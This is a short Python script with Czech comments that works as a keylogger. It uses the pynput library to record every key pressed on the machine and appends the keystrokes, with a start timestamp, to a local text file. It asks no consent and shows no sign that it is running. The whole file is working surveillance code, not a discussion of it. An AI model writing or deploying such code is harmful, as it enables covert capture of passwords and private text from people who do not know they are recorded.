from pynput.keyboard import Listener
import constant
from datetime import datetime


def save_keyboard_clicks_in_file(key):
    ch = str(key)
    ch = ch.replace("'", "")
    if ch == 'Key.space':
        ch = ' '
    if ch == "Key.shift":
        ch = ""
    if ch == 'Key.shift_l':
        ch = ''
    if ch == "Key.ctrl_l":
        ch = ""
    if ch == "Key.alt_l":
        ch = ""
    if ch == "Key.enter":
        ch = "\n"
    with open(constant.txt_file_path, 'a') as f:
        f.write(ch)


def save_keyboard_clicks():
    # na zacatek souboru zapiseme casovou znacku, kdy zaznam zacal
    with open(constant.txt_file_path, 'a') as f:
        f.write(f'\n [ zacatek zaznamu: {datetime.now().strftime("%Y-%m-%d %H:%M:%S")} ] \n')

    with Listener(on_press=save_keyboard_clicks_in_file) as ch:
        ch.join()


save_keyboard_clicks()
